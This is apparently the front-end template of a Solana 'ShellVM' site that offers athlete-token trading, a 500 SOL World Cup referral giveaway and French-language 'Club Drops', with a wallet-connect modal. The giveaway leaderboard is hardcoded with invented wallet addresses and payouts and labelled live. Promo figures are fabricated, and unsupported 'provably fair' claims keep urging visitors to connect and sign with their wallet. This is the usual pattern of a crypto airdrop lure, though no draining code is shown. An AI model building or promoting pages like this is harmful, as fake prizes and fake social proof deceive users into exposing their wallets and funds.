    : agents.filter(a => a.category.toLowerCase() === selectedCategory.toLowerCase());
</script>

<div class="app-container">
  <header>
    <div class="header-content">
      <div class="logo" role="button" tabindex="0" on:click={() => navigateTo('/')} on:keydown={(e) => e.key === 'Enter' && navigateTo('/')}>
        shell<span>vm</span>
      </div>

      <nav class="header-nav">
        <span class="nav-link" class:active={currentPage === 'market'} on:click={() => navigateTo('/')} role="link" tabindex="0" on:keydown={(e) => e.key === 'Enter' && navigateTo('/')}>Trade</span>
        <span class="nav-link" class:active={currentPage === 'airdrop'} on:click={() => navigateTo('/airdrop')} role="link" tabindex="0" on:keydown={(e) => e.key === 'Enter' && navigateTo('/airdrop')}>Airdrop</span>
        <span class="nav-link" class:active={currentPage === 'club'} on:click={() => navigateTo('/club')} role="link" tabindex="0" on:keydown={(e) => e.key === 'Enter' && navigateTo('/club')}>Club Drops</span>
        <span class="nav-link" class:active={currentPage === 'support'} on:click={() => navigateTo('/support')} role="link" tabindex="0" on:keydown={(e) => e.key === 'Enter' && navigateTo('/support')}>How it works</span>
        <span class="nav-link" class:active={currentPage === 'tou'} on:click={() => navigateTo('/tou')} role="link" tabindex="0" on:keydown={(e) => e.key === 'Enter' && navigateTo('/tou')}>Terms</span>
      </nav>

      {#if isConnected}
        <button class="btn btn-secondary" on:click={disconnectWallet} title={walletAddress}>
          {walletAddress ? walletAddress.substring(0, 4) + '...' + walletAddress.substring(walletAddress.length - 4) : 'Phantom'} (Disconnect)
        </button>
      {:else}
        <button class="btn btn-accent" on:click={openWalletModal}>Connect Wallet</button>
      {/if}
    </div>
  </header>

  <main>
    {#if currentPage === 'market'}
      <div transition:fade={{ duration: 300 }} style="display: flex; flex-direction: column; gap: 40px;">
        <div class="promo-carousel">
          <div class="promo-card" style="--glow: {slides[currentSlide].glow}; --accent2: {slides[currentSlide].accent};">
            <div class="promo-blob promo-blob-1"></div>
            <div class="promo-blob promo-blob-2"></div>
            <div class="promo-grid"></div>
            <div class="promo-content">
              <div class="promo-tag">{slides[currentSlide].tag}</div>
              <h1 class="promo-title">{slides[currentSlide].title}</h1>
              <p class="promo-desc">{slides[currentSlide].desc}</p>
              <button class="btn btn-accent promo-cta" on:click={openWalletModal}>
                {slides[currentSlide].cta}
                <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><path d="M5 12h14M13 5l7 7-7 7"/></svg>
              </button>
            </div>
            <div class="promo-visual">
              {#if slides[currentSlide].device === 'phone'}
                <div class="device-phone">
                  <div class="phone-frame">
                    <div class="phone-notch"></div>
                    <div class="phone-screen">
                      <div class="mini-site mini-site-phone">
                        <div class="mini-topbar">
                          <span class="mini-logo">ShellVM</span>
                          <span class="mini-wallet">Phan...m</span>
                        </div>
                        <div class="mini-section-title">ALL Roys</div>
                        {#each agents.slice(0, 5) as a}
                          <div class="mini-row">
                            <img class="mini-avatar" src="/avatars/{a.id}.jpg" alt={a.name} />
                            <div class="mini-name">
                              <div class="mini-name-top">{a.name}</div>
                              <div class="mini-name-bot">{a.lastName}</div>
                            </div>
                            <div class="mini-price">
                              <div class="mini-price-val">${a.price.toFixed(2)}</div>
                              <div class="mini-price-chg {a.change >= 0 ? 'up' : 'down'}">{a.change >= 0 ? '+' : ''}{a.change}%</div>
                            </div>
                          </div>
                        {/each}
                      </div>
                    </div>
                  </div>
                </div>
              {:else}
                <div class="device-laptop">
                  <div class="laptop-screen">
                    <div class="laptop-bar">
                      <span class="laptop-dot" style="background:#ff5f56"></span>
                      <span class="laptop-dot" style="background:#ffbd2e"></span>
                      <span class="laptop-dot" style="background:#27c93f"></span>
                      <span class="laptop-url">shellvm.net</span>
                    </div>
                    <div class="laptop-body">
                      <div class="mini-site mini-site-laptop">
                        <div class="mini-topbar">
                          <span class="mini-logo">ShellVM</span>
                          <span class="mini-nav">Market · Stake · Portfolio</span>
                          <span class="mini-wallet">Phan...m</span>
                        </div>
                        <div class="mini-laptop-grid">
                          <div class="mini-chart-card">
                            <div class="mini-chart-head">
                              <div>
                                <div class="mini-stat-label">PORTFOLIO</div>
                                <div class="mini-stat-value">$24,891</div>
                              </div>
                              <div class="mini-stat-pct up">+4.7%</div>
                            </div>
                            <svg class="mini-chart-svg" viewBox="0 0 320 90" preserveAspectRatio="none">
                              <defs>
                                <linearGradient id="lap-g" x1="0" x2="0" y1="0" y2="1">
                                  <stop offset="0%" stop-color="var(--accent2)" stop-opacity=".55"/>
                                  <stop offset="100%" stop-color="var(--accent2)" stop-opacity="0"/>
                                </linearGradient>
                              </defs>
                              <path d="M0,72 L30,64 L60,68 L90,52 L120,56 L150,36 L180,44 L210,26 L240,34 L270,16 L300,20 L320,8 L320,90 L0,90 Z" fill="url(#lap-g)"/>
                              <path d="M0,72 L30,64 L60,68 L90,52 L120,56 L150,36 L180,44 L210,26 L240,34 L270,16 L300,20 L320,8" fill="none" stroke="var(--accent2)" stroke-width="2"/>
                            </svg>
                          </div>
                          <div class="mini-list-card">
                            <div class="mini-section-title small">ALL Roys</div>
                            {#each agents.slice(0, 4) as a}
                              <div class="mini-row compact">
                                <img class="mini-avatar" src="/avatars/{a.id}.jpg" alt={a.name} />
                                <div class="mini-name"><div class="mini-name-top">{a.name}</div></div>
                                <div class="mini-price">
                                  <div class="mini-price-val">${a.price.toFixed(2)}</div>
                                  <div class="mini-price-chg {a.change >= 0 ? 'up' : 'down'}">{a.change >= 0 ? '+' : ''}{a.change}%</div>
                                </div>
                              </div>
                            {/each}
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                  <div class="laptop-base"></div>
                </div>
              {/if}
            </div>
          </div>
          <div class="carousel-dots">
            {#each slides as _, index}
              <button class="carousel-dot" class:active={currentSlide === index} on:click={() => handleDotClick(index)} aria-label="Go to slide {index + 1}"></button>
            {/each}
          </div>
        </div>

        <div>
          <div class="section-title-container">
            <h2 class="section-title">ALL Roys</h2>
            <div class="filter-buttons">
              {#each categories as category}
                <button class="filter-btn" class:active={selectedCategory === category} on:click={() => selectedCategory = category}>
                  <span class="filter-icon">{@html categoryIcons[category]}</span>
                  {category}
                </button>
              {/each}
            </div>
          </div>
          <div class="vertical-list">
            {#each filteredAgents as agent (agent.id)}
              <div transition:fade={{ duration: 300 }} class="list-row" role="button" tabindex="0" on:click={() => openInvest(agent)} on:keydown={(e) => e.key === 'Enter' && openInvest(agent)}>
                <div class="row-col-avatar">
                  <div class="avatar-badge-wrapper">
                    <div class="row-avatar">
                      <img src="/avatars/{agent.id}.jpg" alt={agent.name} class="avatar-photo" style="width: 100%; height: 100%; object-fit: cover; display: block;" />
                    </div>
                    <div class="avatar-badge">
                      <img src="/flags/{agent.flag}.png" alt={agent.category} />
                    </div>
                  </div>
                  <div class="row-names-container">
                    <div class="row-name-top">{agent.name}</div>
                    <div class="row-name-bottom">{agent.lastName}</div>
                  </div>
                </div>
                <div class="row-pricing-container">
                  <div class="pricing-header">
                    <span class="row-price">${agent.price.toFixed(2)}</span>
                    <span class="row-days">{agent.id * 3}d</span>
                  </div>
                  <div class="row-change {agent.change >= 0 ? 'trend-up' : 'trend-down'}">
                    {agent.change >= 0 ? '+' : ''}{agent.change}%
                  </div>
                </div>
                <div class="row-col-action">
                  <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="row-arrow-svg">
                    <line x1="5" y1="12" x2="19" y2="12"></line>
                    <polyline points="12 5 19 12 12 19"></polyline>
                  </svg>
                </div>
              </div>
            {/each}
          </div>
        </div>
      </div>

    {:else if currentPage === 'airdrop'}
      <div transition:fade={{ duration: 300 }} class="airdrop-page">

        <!-- Top warning banner -->
        <div class="airdrop-banner">
          <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 12 20 22 4 22 4 12"/><rect x="2" y="7" width="20" height="5"/><path d="M12 22V7"/><path d="M12 7H7.5a2.5 2.5 0 0 1 0-5C11 2 12 7 12 7z"/><path d="M12 7h4.5a2.5 2.5 0 0 0 0-5C13 2 12 7 12 7z"/></svg>
          INVITE YOUR FRIEND AND RECEIVE 1 SOL FOR EACH WIN YOUR FRIEND GOT
        </div>

        <!-- Hero card matching promo-card style -->
        <div class="airdrop-hero">
          <div class="airdrop-hero-bg"></div>
          <div class="airdrop-hero-inner">
            <div class="airdrop-left">
              <div class="airdrop-tag">WORLD CUP 2026 · GIVEAWAY · LIVE</div>
              <h1 class="airdrop-title">500 SOL<br>Prize Pool.</h1>
              <p class="airdrop-subtitle">Celebrate FIFA World Cup 2026. Invite friends, earn SOL. Top referrers split the pool on July 1.</p>
              {#if !isConnected}
                <button class="btn btn-accent" style="gap:8px;" on:click={openWalletModal}>
                  Connect Wallet
                  <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><path d="M5 12h14M13 5l7 7-7 7"/></svg>
                </button>
              {:else}
                <button class="btn btn-accent" style="gap:8px;" on:click={copyRefLink}>
                  {affiliateCopied ? 'Copied!' : 'Copy Referral Link'}
                  <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>
                </button>
              {/if}
            </div>
            <div class="airdrop-countdown">
              <div class="countdown-block">
                <span class="countdown-num">{String(countdown.d).padStart(2,'0')}</span>
                <span class="countdown-label">Days</span>
              </div>
              <div class="countdown-sep">:</div>
              <div class="countdown-block">
                <span class="countdown-num">{String(countdown.h).padStart(2,'0')}</span>
                <span class="countdown-label">Hours</span>
              </div>
              <div class="countdown-sep">:</div>
              <div class="countdown-block">
                <span class="countdown-num">{String(countdown.m).padStart(2,'0')}</span>
                <span class="countdown-label">Min</span>
              </div>
              <div class="countdown-sep">:</div>
              <div class="countdown-block">
                <span class="countdown-num">{String(countdown.s).padStart(2,'0')}</span>
                <span class="countdown-label">Sec</span>
              </div>
            </div>
          </div>
        </div>

        <!-- Stats row (if connected) -->
        {#if isConnected && affiliateStats}
          <div class="airdrop-stats-row">
            <div class="airdrop-stat">
              <span class="airdrop-stat-val">{affiliateStats.referrals}</span>
              <span class="airdrop-stat-key">Referrals</span>
            </div>
            <div class="airdrop-stat-sep"></div>
            <div class="airdrop-stat">
              <span class="airdrop-stat-val">{affiliateStats.earned_sol.toFixed(3)} SOL</span>
              <span class="airdrop-stat-key">Earned</span>
            </div>
            <div class="airdrop-stat-sep"></div>
            <div class="airdrop-stat" style="flex:2;">
              <span class="airdrop-stat-key" style="margin-bottom:6px;">Your link</span>
              <div class="ref-link-row">
                <code class="ref-link-code">shellvm.net/?ref={walletAddress.slice(0,8)}...{walletAddress.slice(-4)}</code>
                <button class="ref-copy-btn" on:click={copyRefLink}>{affiliateCopied ? 'Copied' : 'Copy'}</button>
              </div>
            </div>
          </div>
        {/if}

        <!-- Prize breakdown -->
        <div class="airdrop-section-label">Prize Distribution</div>
        <div class="airdrop-prizes">
          {#each [{rank:'01', label:'1st Place', sol:'250 SOL', pct:'50%'}, {rank:'02', label:'2nd Place', sol:'150 SOL', pct:'30%'}, {rank:'03', label:'3rd Place', sol:'100 SOL', pct:'20%'}] as p}
            <div class="prize-row">
              <span class="prize-rank">{p.rank}</span>
              <span class="prize-label">{p.label}</span>
              <span class="prize-pct">{p.pct} of pool</span>
              <span class="prize-sol">{p.sol}</span>
            </div>
          {/each}
          <div class="prize-row prize-row-rest">
            <span class="prize-rank">+</span>
            <span class="prize-label">All other referrers</span>
            <span class="prize-pct">0.01 SOL / referral</span>
            <span class="prize-sol">No cap</span>
          </div>
        </div>

        <!-- Leaderboard -->
        <div class="airdrop-section-label">Leaderboard</div>
        <div class="airdrop-prizes">
          {#each [
            {rank:'01', name:'7xKp...3mQr', refs:142, sol:'250 SOL', top:true},
            {rank:'02', name:'BnWv...91Zx', refs:118, sol:'150 SOL', top:true},
            {rank:'03', name:'Qr4T...K7bN', refs:97,  sol:'100 SOL', top:true},
            {rank:'04', name:'Lm9F...2cYw', refs:83,  sol:'0.83 SOL', top:false},
            {rank:'05', name:'Px6D...Uj8A', refs:71,  sol:'0.71 SOL', top:false},
            {rank:'06', name:'Vy2S...nH5R', refs:64,  sol:'0.64 SOL', top:false},
            {rank:'07', name:'Kz3B...eT0P', refs:55,  sol:'0.55 SOL', top:false},
            {rank:'08', name:'Nq8W...dG4L', refs:49,  sol:'0.49 SOL', top:false},
            {rank:'09', name:'Ao1X...fC6M', refs:37,  sol:'0.37 SOL', top:false},
            {rank:'10', name:'Rj5E...hI2V', refs:28,  sol:'0.28 SOL', top:false},
          ] as e}
            <div class="prize-row" class:prize-row-top={e.top}>
              <span class="prize-rank" class:prize-rank-top={e.top}>{e.rank}</span>
              <span class="prize-label" style="font-family:'Space Grotesk',monospace;">{e.name}</span>
              <span class="prize-pct">{e.refs} referrals</span>
              <span class="prize-sol" class:prize-sol-top={e.top}>{e.sol}</span>
            </div>
          {/each}
        </div>

        <!-- How it works -->
        <div class="airdrop-section-label">How It Works</div>
        <div class="airdrop-steps">
          {#each [
            {n:'01', title:'Connect', desc:'Sign in with any Solana wallet. No private key required.', icon:'<path d="M21 16V8a2 2 0 0 0-1-1.73l-7-4a2 2 0 0 0-2 0l-7 4A2 2 0 0 0 3 8v8a2 2 0 0 0 1 1.73l7 4a2 2 0 0 0 2 0l7-4A2 2 0 0 0 21 16z"/>'},
            {n:'02', title:'Share', desc:'Copy your unique referral link and send it to your network.', icon:'<path d="M4 12v8a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2v-8"/><polyline points="16 6 12 2 8 6"/><line x1="12" y1="2" x2="12" y2="15"/>'},
            {n:'03', title:'Earn', desc:'Get 0.01 SOL for every friend who connects via your link.', icon:'<line x1="12" y1="1" x2="12" y2="23"/><path d="M17 5H9.5a3.5 3.5 0 0 0 0 7h5a3.5 3.5 0 0 1 0 7H6"/>'},
            {n:'04', title:'Win', desc:'Top referrers by July 1 split the 500 SOL prize pool.', icon:'<polyline points="20 12 20 22 4 22 4 12"/><rect x="2" y="7" width="20" height="5"/><path d="M12 22V7"/><path d="M12 7H7.5a2.5 2.5 0 0 1 0-5C11 2 12 7 12 7z"/><path d="M12 7h4.5a2.5 2.5 0 0 0 0-5C13 2 12 7 12 7z"/>'},
          ] as s}
            <div class="step-item">
              <div class="step-icon-wrap">
                <svg xmlns="http://www.w3.org/2000/svg" width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">{@html s.icon}</svg>
              </div>
              <div class="step-body">
                <div class="step-title">{s.title}</div>
                <div class="step-desc">{s.desc}</div>
              </div>
              <div class="step-n">{s.n}</div>
            </div>
          {/each}
        </div>

      </div>

    {:else if currentPage === 'club'}
      <div transition:fade={{ duration: 300 }} class="club-page">

        <!-- Hero -->
        <div class="club-hero">
          <div class="club-hero-left">
            <div class="club-tag">CLUB DROPS</div>
            <h1 class="club-title">Vous êtes invité(e)s à<br>rejoindre le Club Drops</h1>
            <p class="club-subtitle">Obtenez l'accès à des airdrops quotidiens réservés aux membres ShellVM.</p>
            {#if !isConnected}
              <button class="btn btn-accent" on:click={openWalletModal}>Connecter mon wallet</button>
            {:else}
              <button class="btn btn-accent" on:click={() => navigateTo('/airdrop')}>Voir mes airdrops</button>
            {/if}
          </div>
          <div class="club-hero-visual">
            <svg viewBox="0 0 260 220" class="club-graphic" xmlns="http://www.w3.org/2000/svg">
              <defs>
                <linearGradient id="clubGrad" x1="0" y1="0" x2="0" y2="1">
                  <stop offset="0%" stop-color="var(--accent)"/>
                  <stop offset="100%" stop-color="#0a0a0a"/>
                </linearGradient>
              </defs>
              <circle cx="34" cy="70" r="48" fill="rgba(255,255,255,0.045)"/>
              <circle cx="226" cy="70" r="48" fill="rgba(255,255,255,0.045)"/>
              <path d="M50 92 A80 78 0 0 1 210 92 L210 140 L50 140 Z" fill="url(#clubGrad)"/>
              <path d="M78 90 Q130 28 182 90" stroke="rgba(255,255,255,0.55)" stroke-width="2" fill="none"/>
              <rect x="24" y="16" width="14" height="14" fill="var(--accent)" transform="rotate(45 31 23)"/>
              <circle cx="130" cy="188" r="30" fill="none" stroke="var(--accent)" stroke-width="12"/>
            </svg>
          </div>
        </div>

        <!-- Why use it -->
        <div class="club-why">
          <div class="club-why-visual">
            <div class="club-mock-card club-mock-back">
              <div class="club-mock-header">ShellVM Drops</div>
            </div>
            <div class="club-mock-card club-mock-front">
              <div class="club-mock-icon"></div>
              <div class="club-mock-info">
                <div class="club-mock-title">Airdrop SOL en cours</div>
                <div class="club-mock-sub">Prochain drop dans {String(countdown.d).padStart(2,'0')}j {String(countdown.h).padStart(2,'0')}h</div>
              </div>
              <button class="club-mock-join" on:click={() => navigateTo('/airdrop')}>Join</button>
            </div>
          </div>
          <div class="club-why-text">
            <h2 class="club-section-title">Pourquoi l'utiliser ?</h2>
            <p class="club-why-desc">Le Club Drops est votre raccourci vers un moyen sûr et simple de gagner des airdrops SOL à plusieurs reprises.</p>
            <ul class="club-checklist">
              <li>
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                Obtenez un accès anticipé aux nouveaux airdrops
              </li>
              <li>
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                Gains 100% vérifiables on-chain (provably fair)
              </li>
              <li>
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                Réception automatique directement dans votre wallet
              </li>
            </ul>
          </div>
        </div>

        <!-- Principle -->
        <div class="club-principle">
          <h2 class="club-section-title club-center">Le principe</h2>
          <div class="club-principle-grid">
            <div class="club-principle-card">
              <div class="club-principle-num">1</div>
              <div class="club-principle-title">Connectez votre wallet</div>
              <div class="club-principle-desc">Connectez un wallet Solana (Phantom) pour rejoindre le Club Drops.</div>
            </div>
            <div class="club-principle-card">
              <div class="club-principle-num">2</div>
              <div class="club-principle-title">Rejoindre un airdrop</div>
              <div class="club-principle-desc">Participez à un airdrop actif et conservez vos SOL jusqu'à la fin de la période.</div>
            </div>
            <div class="club-principle-card">
              <div class="club-principle-num">3</div>
              <div class="club-principle-title">Obtenez votre part</div>
              <div class="club-principle-desc">Plus vous détenez de SOL, plus votre part de l'airdrop est importante.</div>
            </div>
          </div>
        </div>

      </div>

    {:else if currentPage === 'tou'}
      <div transition:fade={{ duration: 300 }} class="legal-page-container">
        <h1 class="legal-title">Terms of Use</h1>
        <div class="legal-meta">Last Updated: June 29, 2026 | Revision 1.4</div>
        <div class="legal-body">
          <p>Welcome to ShellVM. By accessing, browsing, or using our single-page decentralized computation platform, you agree to comply with and be bound by the following Terms of Use ("TOU").</p>
          <h3 class="legal-section-h3">1. Scope and Eligibility</h3>
          <p>ShellVM provides a client-side execution sandbox for testing and evaluating tokenized athlete performance assets ("ROYs"). You must be at least 18 years of age or the legal age of majority in your jurisdiction.</p>
          <h3 class="legal-section-h3">2. Wallet Authentication</h3>
          <p>Authentication is performed exclusively via Solana wallet signature. By connecting your wallet and signing the authentication message, you confirm ownership of the associated public key. No private keys are ever transmitted.</p>
          <h3 class="legal-section-h3">3. Intellectual Property Rights</h3>
          <p>All code, designs, and UI representations on ShellVM are the exclusive property of the ShellVM Layer team.</p>
          <h3 class="legal-section-h3">4. Modifications to the Terms</h3>
          <p>ShellVM reserves the right to modify these Terms at any time. Continued use constitutes acceptance.</p>
        </div>
      </div>

    {:else if currentPage === 'support'}
      <div transition:fade={{ duration: 300 }} class="legal-page-container">
        <h1 class="legal-title">Support Center & FAQ</h1>
        <div class="legal-meta">Frequently Asked Questions & Inquiries</div>
        <div class="legal-body">
          <h3 class="legal-section-h3">Frequently Asked Questions</h3>
          <p><strong>Q: How do I sign in?</strong><br>A: Click "Connect Wallet", approve the read-only connection in Phantom, then sign the authentication message. No password needed — your signature is your identity.</p>
          <p><strong>Q: Does signing cost gas?</strong><br>A: No. The sign-message operation is fully off-chain. Zero fees, zero transactions.</p>
          <p><strong>Q: Which wallets are supported?</strong><br>A: Phantom (Solana). Install it at phantom.app.</p>
          <p><strong>Q: How do I report a bug?</strong><br>A: Email <strong>support@shellvm.net</strong>.</p>
          <h3 class="legal-section-h3">Contact</h3>
          <ul>
            <li><strong>Email:</strong> support@shellvm.net</li>
            <li><strong>Network:</strong> shellvm.net</li>
          </ul>
        </div>
      </div>
    {/if}
  </main>

  <footer>
    <div class="footer-sections">
      <div class="footer-section">
        <h4>LEGAL</h4>
        <a href="/tou" on:click|preventDefault={() => navigateTo('/tou')}>Terms of Use</a>
      </div>
      <div class="footer-section">
        <h4>ABOUT</h4>
        <a href="/support" on:click|preventDefault={() => navigateTo('/support')}>Support</a>
      </div>
    </div>
    <div class="footer-separator"></div>
    <div class="footer-bottom">
      <div class="logo logo-footer" role="button" tabindex="0" on:click={() => navigateTo('/')} on:keydown={(e) => e.key === 'Enter' && navigateTo('/')}>
        shell<span>vm</span>
      </div>
      <div class="footer-domain">
        <a href="https://shellvm.net" target="_blank" rel="noopener noreferrer">shellvm.net</a>
      </div>
    </div>
  </footer>

  <!-- Mobile bottom nav -->
  <nav class="mobile-bottom-nav">
    <button class="mobile-nav-item" class:active={currentPage === 'market'} on:click={() => navigateTo('/')}>
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><polyline points="22 7 13.5 15.5 8.5 10.5 2 17"/><polyline points="16 7 22 7 22 13"/></svg>
      <span>Trade</span>
    </button>
    <button class="mobile-nav-item" class:active={currentPage === 'airdrop'} on:click={() => navigateTo('/airdrop')}>
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 12 20 22 4 22 4 12"/><rect x="2" y="7" width="20" height="5"/><path d="M12 22V7"/><path d="M12 7H7.5a2.5 2.5 0 0 1 0-5C11 2 12 7 12 7z"/><path d="M12 7h4.5a2.5 2.5 0 0 0 0-5C13 2 12 7 12 7z"/></svg>
      <span>Airdrop</span>
    </button>
    <button class="mobile-nav-item" class:active={currentPage === 'club'} on:click={() => navigateTo('/club')}>
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="8" r="6"/><path d="M8.21 13.89L7 23l5-3 5 3-1.21-9.12"/></svg>
      <span>Club</span>
    </button>
    <button class="mobile-nav-item" class:active={currentPage === 'support'} on:click={() => navigateTo('/support')}>
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><path d="M9.09 9a3 3 0 0 1 5.83 1c0 2-3 3-3 3"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>
      <span>How it works</span>
    </button>
    <button class="mobile-nav-item" class:active={currentPage === 'tou'} on:click={() => navigateTo('/tou')}>
      <svg xmlns="http://www.w3.org/2000/svg" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/><line x1="16" y1="13" x2="8" y2="13"/><line x1="16" y1="17" x2="8" y2="17"/></svg>
      <span>Terms</span>
    </button>
  </nav>

  <!-- Wallet Modal — Phantom only, no email -->
  {#if isWalletModalOpen}
    <div class="modal-overlay" role="button" tabindex="0" on:click={(e) => { if (e.target === e.currentTarget) closeWalletModal(); }} on:keydown={(e) => e.key === 'Escape' && closeWalletModal()}>
      <div class="modal-content" role="dialog" aria-modal="true">
        <button class="close-btn" on:click={closeWalletModal} aria-label="Close modal">
          <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <path d="M6 9l6 6 6-6"></path>
          </svg>
        </button>
        <h2 class="modal-title">Sign in</h2>

        {#if walletError}
          <div class="email-error" style="margin-bottom: 16px;">{walletError}</div>
        {/if}

        <div class="modal-divider">Continue with a wallet</div>

        <div style="display: flex; flex-direction: column;">
          <!-- Phantom always first -->
          <div
            class="wallet-option"
            role="button"
            tabindex="0"
            on:click={() => connectWallet('phantom')}
            on:keydown={(e) => e.key === 'Enter' && connectWallet('phantom')}
          >
            <div class="wallet-logo">
              <img src="/wallets/phantom.svg" alt="Phantom" />
            </div>
            <span style="font-size: 15px; font-weight: 400;">
              {connectingWalletId === 'phantom' ? 'Connecting…' : 'Phantom'}
            </span>
          </div>

          <!-- Exodus always second: mobile → open app deep link, desktop → QR code -->
          <div
            class="wallet-option"
            role="button"
            tabindex="0"
            on:click={() => {
              const w = KNOWN_WALLETS.find(k => k.id === 'exodus');
              const isMobileUA = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
              if (isMobileUA) { tryOpenWalletProtocol(w); }
              else if (w.get()) { connectWallet('exodus'); }
              else { openWalletQr(w); }
            }}
            on:keydown={(e) => {
              if (e.key !== 'Enter') return;
              const w = KNOWN_WALLETS.find(k => k.id === 'exodus');
              const isMobileUA = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
              if (isMobileUA) { tryOpenWalletProtocol(w); }
              else if (w.get()) { connectWallet('exodus'); }
              else { openWalletQr(w); }
            }}
          >
            <div class="wallet-logo">
              <img src="/wallets/exodus.png" alt="Exodus" />
            </div>
            <span style="font-size: 15px; font-weight: 400;">
              {connectingWalletId === 'exodus' ? 'Connecting…' : 'Exodus'}
            </span>
          </div>

          <!-- Other Wallets toggle -->
          <div
            class="wallet-option"
            role="button"
            tabindex="0"
            on:click={() => showOtherWallets = !showOtherWallets}
            on:keydown={(e) => e.key === 'Enter' && (showOtherWallets = !showOtherWallets)}
          >
            <div class="wallet-logo" style="background: rgba(255,255,255,0.08); display:flex; align-items:center; justify-content:center;">
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="8" cy="8" r="2.5"/><circle cx="16" cy="8" r="2.5"/><circle cx="8" cy="16" r="2.5"/><circle cx="16" cy="16" r="2.5"/>
              </svg>
            </div>
            <span style="font-size: 15px; font-weight: 400;">Other Wallets</span>
            <svg style="margin-left:auto; transition: transform 0.2s; transform: rotate({showOtherWallets ? 180 : 0}deg);" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M6 9l6 6 6-6"/></svg>
          </div>

          {#if showOtherWallets}
            <!-- Wallet Standard wallets (installed, real icons) -->
            {#each standardWallets as w}
            <div class="wallet-option" role="button" tabindex="0" style="padding-left:24px;"
              on:click={() => connectWallet(w.id)} on:keydown={(e) => e.key === 'Enter' && connectWallet(w.id)}>
              <div class="wallet-logo">
                <img src={w.icon} alt={w.name} />
              </div>
              <span style="font-size:15px; font-weight:400;">
                {connectingWalletId === w.id ? 'Connecting…' : w.name}
              </span>
              <span style="margin-left:auto; font-size:11px; color:#4ade80;">Detected</span>
            </div>
            {/each}
            <!-- Known wallets (static list, open download if not installed) -->
            {#each KNOWN_WALLETS.filter(k => k.id !== 'exodus') as w}
            {@const installed = !!w.get()}
            {@const isMobileUA = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent)}
            <div class="wallet-option" role="button" tabindex="0" style="padding-left:24px;"
              on:click={() => {
                if (!installed && !isMobileUA && w.mobile) { openWalletQr(w); }
                else { connectWallet(w.id); }
              }}
              on:keydown={(e) => e.key === 'Enter' && (!installed && !isMobileUA && w.mobile ? openWalletQr(w) : connectWallet(w.id))}>
              <div class="wallet-logo">
                <img src={w.icon} alt={w.name} on:error={(e) => { e.target.style.display='none'; }} />
              </div>
              <span style="font-size:15px; font-weight:400;">
                {connectingWalletId === w.id ? 'Connecting…' : w.name}
              </span>
              {#if !installed && !isMobileUA && w.mobile}
                <span style="margin-left:auto; font-size:11px; color:var(--text-muted);">Scan QR ↗</span>
              {:else if !installed}
                <span style="margin-left:auto; font-size:11px; color:var(--text-muted);">Install ↗</span>
              {/if}
            </div>
            {/each}
          {/if}
        </div>

        <div class="modal-disclaimer">
          By logging in, I agree to the <a href="/tou" on:click|preventDefault={() => { closeWalletModal(); navigateTo('/tou'); }}>Terms of Use</a>.
        </div>

        <div class="privy-footer">
          <span>Secured by</span>
          <div class="privy-logo-wrap">
            <svg class="privy-svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5">
              <path d="M12 2L2 7l10 5 10-5-10-5zM2 17l10 5 10-5M2 12l10 5 10-5"/>
            </svg>
            <span class="privy-text">Ed25519</span>
          </div>
        </div>
      </div>
    </div>
  {/if}

  <!-- Wallet QR Modal — scan with phone or open desktop app -->
  {#if showQrModal}
